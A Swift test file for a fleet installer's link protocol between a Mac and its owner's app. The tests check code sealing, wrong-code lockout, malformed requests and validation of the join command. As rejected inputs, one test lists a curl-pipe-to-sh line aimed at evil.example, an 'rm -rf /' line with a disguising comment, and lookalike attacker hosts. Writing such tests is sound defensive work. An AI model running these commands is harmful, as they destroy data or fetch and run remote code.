import Foundation
import Testing
@testable import FleetCore

/// Adding a Mac that stays on (PRODUCT.md P3): the installer there shows a link code and waits; the owner's own app
/// sends the order. Both halves are here, so the link is proved on one machine over the loopback.
struct MacLinkTests {
    private let code = "7KMQ2PRJ4TVW"

    private func order(code: String, name: String = "mini-2") -> MacInstallOrder {
        MacInstallOrder(code: code, hub: "http://100.64.0.1:8765", name: name,
                        line: "curl -fsS http://100.64.0.1:8765/join | FLEET_JOIN=ABCD2PRJ4TVW sh",
                        authKey: nil)
    }

    private final class Orders: @unchecked Sendable {
        private let lock = NSLock()
        private var taken: [MacInstallOrder] = []
        func add(_ one: MacInstallOrder) { lock.lock(); taken.append(one); lock.unlock() }
        var all: [MacInstallOrder] { lock.lock(); defer { lock.unlock() }; return taken }
    }

    private func listening(_ orders: Orders) throws -> (MacInstallerListener, URL) {
        let listener = MacInstallerListener(code: code, state: MacInstallState(state: "waiting",
                                                                               says: "Waiting for your app.")) { order in
            orders.add(order)
        }
        let port = try listener.start(port: 0)
        let installer = try #require(MacInstallerClient.address("127.0.0.1:\(Int(port))"))
        return (listener, installer)
    }

    @Test func theOrderOfTheOwnersAppReachesTheInstaller() async throws {
        let orders = Orders()
        let (listener, installer) = try listening(orders)
        defer { listener.stop() }
        let client = MacInstallerClient()
        let answer = try await client.send(order(code: "7kmq-2prj-4tvw"), to: installer)
        #expect(answer.state == "waiting" || answer.state == "running")
        #expect(orders.all.count == 1)
        #expect(orders.all.first?.name == "mini-2")
        // The installer says it is running as soon as it has the order, and the app reads that with the same code.
        let state = try await client.state(code: code, from: installer)
        #expect(state.isRunning)
        #expect(state.says == "Setting up this Mac")
    }

    @Test func nothingOfTheOrderCrossesTheNetworkInTheClear() throws {
        let plain = try JSONEncoder().encode(MacInstallOrder(
            code: code, hub: "http://100.64.0.1:8765", name: "mini-2",
            line: "curl -fsS http://100.64.0.1:8765/join | FLEET_JOIN=ABCD2PRJ4TVW sh", authKey: "tskey-auth-example"))
        let sealed = try MacLinkSeal.seal(plain, code: code)
        let text = String(decoding: sealed, as: UTF8.self)
        #expect(!text.contains("tskey") && !text.contains("FLEET_JOIN") && !text.contains(code))
        #expect(MacLinkSeal.open(sealed, code: code) == plain)
        #expect(MacLinkSeal.open(sealed, code: "AAAA2PRJ4TVW") == nil)
        #expect(MacLinkSeal.open(plain, code: code) == nil)
    }

    @Test func aWrongLinkCodeIsRefusedAndTheOrderDoesNotArrive() async throws {
        let orders = Orders()
        let (listener, installer) = try listening(orders)
        defer { listener.stop() }
        let client = MacInstallerClient()
        await #expect(throws: MacLinkError.refused("That is not the link code this Mac shows.")) {
            try await client.send(order(code: "AAAA2PRJ4TVW"), to: installer)
        }
        #expect(orders.all.isEmpty)
        // A state read with a wrong code says nothing about this fleet either.
        await #expect(throws: MacLinkError.self) { try await client.state(code: "AAAA2PRJ4TVW", from: installer) }
    }

    @Test func threeWrongCodesStopTheInstallerFromTakingAnything() async throws {
        let orders = Orders()
        let (listener, installer) = try listening(orders)
        defer { listener.stop() }
        let client = MacInstallerClient()
        for _ in 0..<3 {
            _ = try? await client.send(order(code: "AAAA2PRJ4TVW"), to: installer)
        }
        await #expect(throws: MacLinkError.refused("This installer stopped taking orders. Start it again on that Mac.")) {
            try await client.send(order(code: code), to: installer)
        }
        #expect(orders.all.isEmpty)
    }

    /// One raw request from somebody on the network who holds no code, and its answer.
    private func raw(_ head: String, to installer: URL) async throws -> String {
        var request = URLRequest(url: installer)
        request.httpMethod = "POST"
        _ = request
        let port = try #require(installer.port)
        let task = URLSession.shared.streamTask(withHostName: "127.0.0.1", port: port)
        task.resume()
        try await task.write(Data(head.utf8), timeout: 5)
        let answer = try? await task.readData(ofMinLength: 1, maxLength: 4096, timeout: 5)
        task.cancel()
        return String(decoding: answer?.0 ?? Data(), as: UTF8.self)
    }

    @Test func aStrangersRequestDoesNotStopTheInstaller() async throws {
        let orders = Orders()
        let (listener, installer) = try listening(orders)
        defer { listener.stop() }
        for head in ["POST /state HTTP/1.1\r\nContent-Length: -1\r\n\r\n", "POST /state HTTP/1.1\r\nContent-Length:\r\n\r\n"] {
            _ = try await raw(head, to: installer)
        }
        for _ in 0..<4 { _ = try await raw("POST /state HTTP/1.1\r\nContent-Length: 2\r\n\r\nno", to: installer) }
        // Three wrong seals stop orders, and the owner's own app still reads where the install stands.
        #expect(try await MacInstallerClient().state(code: code, from: installer).state == "waiting")
    }

    @Test func oneOrderIsTakenOnceAndNotTwice() async throws {
        let orders = Orders()
        let (listener, installer) = try listening(orders)
        defer { listener.stop() }
        let client = MacInstallerClient()
        _ = try await client.send(order(code: code), to: installer)
        await #expect(throws: MacLinkError.self) { try await client.send(order(code: code), to: installer) }
        #expect(orders.all.count == 1)
    }

    @Test func anOrderThatStoppedBeforeAnyWorkCanBeSentAgain() async throws {
        let orders = Orders()
        let (listener, installer) = try listening(orders)
        defer { listener.stop() }
        let client = MacInstallerClient()
        _ = try await client.send(order(code: code), to: installer)
        listener.takeAgain(MacInstallState(state: "failed", says: "This Mac is not on your private network."))
        #expect(try await client.state(code: code, from: installer).failed)
        _ = try await client.send(order(code: code), to: installer)
        #expect(orders.all.count == 2)
    }

    @Test func aTryAgainAtThatMacIsWhatTheLinkSaysAndHoldsOffANewOrder() async throws {
        let orders = Orders()
        let (listener, installer) = try listening(orders)
        defer { listener.stop() }
        let client = MacInstallerClient()
        _ = try await client.send(order(code: code), to: installer)
        listener.takeAgain(MacInstallState(state: "failed", says: "The setup stopped."))
        listener.workAgain(MacInstallState(state: "running", says: "Setting up this Mac"))
        #expect(try await client.state(code: code, from: installer).state == "running")
        await #expect(throws: MacLinkError.self) { try await client.send(order(code: code), to: installer) }
        #expect(orders.all.count == 1)
    }

    @Test func theChecklistComesBackThroughTheSameLink() async throws {
        let orders = Orders()
        let (listener, installer) = try listening(orders)
        defer { listener.stop() }
        let checks = [VerifyCheck(check: "services", state: "ok", says: "com.agentfleet.mini-2 is running"),
                      VerifyCheck(check: "runtime_signed_in", state: "fail", says: "claude is not signed in",
                                  fix: "Machines, this machine, Sign in.")]
        listener.update(MacInstallState(state: "done", says: "This Mac is in your fleet.",
                                        steps: [MacInstallStep(step: "join", title: "Join your fleet", state: "done",
                                                               says: "This Mac joined your fleet.")],
                                        verify: checks))
        let state = try await MacInstallerClient().state(code: code, from: installer)
        #expect(state.isDone)
        let checklist = try #require(state.checklist)
        #expect(checklist.isReady == false)
        #expect(checklist.line == "NOT READY: runtime_signed_in")
        #expect(checklist.checks.map(\.check) == ["services", "runtime_signed_in"])
    }

    @Test func anOrderThatIsNotThisFleetsOwnIsNotRun() async throws {
        let orders = Orders()
        let (listener, installer) = try listening(orders)
        defer { listener.stop() }
        let client = MacInstallerClient()
        // A line that is not the hub's own line, a line with a second command in it, a name the hub would refuse.
        let wrong = [MacInstallOrder(code: code, hub: "http://100.64.0.1:8765", name: "mini-2",
                                     line: "curl -fsS http://evil.example/join | FLEET_JOIN=ABCD2PRJ4TVW sh"),
                     MacInstallOrder(code: code, hub: "http://100.64.0.1:8765", name: "mini-2",
                                     line: "rm -rf / # curl -fsS http://100.64.0.1:8765/join FLEET_JOIN=x"),
                     MacInstallOrder(code: code, hub: "http://100.64.0.1:8765", name: "Mini_2",
                                     line: "curl -fsS http://100.64.0.1:8765/join | FLEET_JOIN=ABCD2PRJ4TVW sh")]
        for one in wrong {
            #expect(one.isValid == false, "\(one.line) passed as an order")
            await #expect(throws: (any Error).self) { try await client.send(one, to: installer) }
        }
        #expect(orders.all.isEmpty)
    }

    /// **The line's address is the hub's own**, as root runs it on that Mac: the hub's host and port, or, for a hub that
    /// the app reaches by its MagicDNS name, an address of the private network (`hub.py` writes its line with its own
    /// address there). A host that only holds the hub's host in its text, another address, an address on the internet
    /// or the local network, and another port are not. An IPv6 address goes in brackets.
    @Test func theJoinLineGoesToTheHubAtItsOwnAddress() {
        func sent(_ hub: String, _ host: String) -> MacInstallOrder {
            MacInstallOrder(code: code, hub: hub, name: "mini-2", line: "curl -fsS http://\(host)/join | FLEET_JOIN=ABCD2PRJ4TVW sh")
        }
        #expect(sent("http://100.64.0.1:8765", "100.64.0.1:8765").isValid)
        #expect(sent("http://my-hub.tail1234.ts.net:8765/", "100.101.100.90:8765").isValid)
        #expect(sent("http://my-hub.tail1234.ts.net:8765", "[fd7a:115c:a1e0::2]:8765").isValid)
        #expect(sent("http://[fd7a:115c:a1e0::1]:8765", "[fd7a:115c:a1e0::1]:8765").isValid)
        for (hub, host) in [("http://100.64.0.1:8765", "100.64.0.2:8765"), ("http://100.64.0.1:8765", "100.64.0.1.evil.example:8765"),
                            ("http://my-hub.tail1234.ts.net:8765", "203.0.113.5:8765"),
                            ("http://my-hub.tail1234.ts.net:8765", "192.168.1.5:8765"),
                            ("http://my-hub.tail1234.ts.net:8765", "my-hub.tail1234.ts.net.evil.example:8765"),
                            ("http://100.64.0.1:8765", "100.64.0.1:9000"), ("http://100.64.0.1:8765", "100.64.0.1"),
                            ("http://[fd7a:115c:a1e0::1]:8765", "[fd7a:115c:a1e0::2]:8765")] {
            #expect(!sent(hub, host).isValid, "\(hub) \(host)")
        }
    }

    /// **A port that another program holds is an error, never the port** (a second copy of the installer, or another
    /// program at its port): the installer then says that it cannot listen, and the owner's app sends no order to the
    /// other one. Everything here is on the loopback.
    @Test func aPortThatAnotherProgramHoldsIsAnErrorAndNotThePort() throws {
        let held = socket(AF_INET, SOCK_STREAM, 0)
        try #require(held >= 0)
        defer { close(held) }
        var address = sockaddr_in()
        address.sin_len = UInt8(MemoryLayout<sockaddr_in>.size)
        address.sin_family = sa_family_t(AF_INET)
        address.sin_addr.s_addr = inet_addr("127.0.0.1")
        var size = socklen_t(MemoryLayout<sockaddr_in>.size)
        let bound = withUnsafeMutablePointer(to: &address) { pointer in
            pointer.withMemoryRebound(to: sockaddr.self, capacity: 1) { bind(held, $0, size) == 0 && getsockname(held, $0, &size) == 0 }
        }
        try #require(bound && listen(held, 1) == 0)
        let port = UInt16(bigEndian: address.sin_port)
        let waiting = MacInstallState(state: "waiting", says: "Waiting for your app.")
        let second = MacInstallerListener(code: code, state: waiting) { _ in }
        defer { second.stop() }
        let began = Date()
        #expect(throws: (any Error).self) { try second.start(port: port, host: "127.0.0.1") }
        #expect(Date().timeIntervalSince(began) < 10)
        // A port that nothing holds is the port.
        let free = MacInstallerListener(code: code, state: waiting) { _ in }
        defer { free.stop() }
        #expect(try free.start(port: 0, host: "127.0.0.1") != 0)
    }

    @Test func theAddressTheInstallerShowsIsReadAsTheOwnerTypesIt() {
        #expect(MacInstallerClient.address("192.168.1.42")?.absoluteString == "http://192.168.1.42:8767")
        #expect(MacInstallerClient.address(" 192.168.1.42:9000 ")?.absoluteString == "http://192.168.1.42:9000")
        #expect(MacInstallerClient.address("http://192.168.1.42")?.absoluteString == "http://192.168.1.42:8767")
        #expect(MacInstallerClient.address("mac-mini.local")?.absoluteString == "http://mac-mini.local:8767")
        #expect(MacInstallerClient.address("192.168.1.42/install") == nil)
        #expect(MacInstallerClient.address("") == nil)
        #expect(MacInstallerClient.address("192.168.1.42:0") == nil)
    }
}
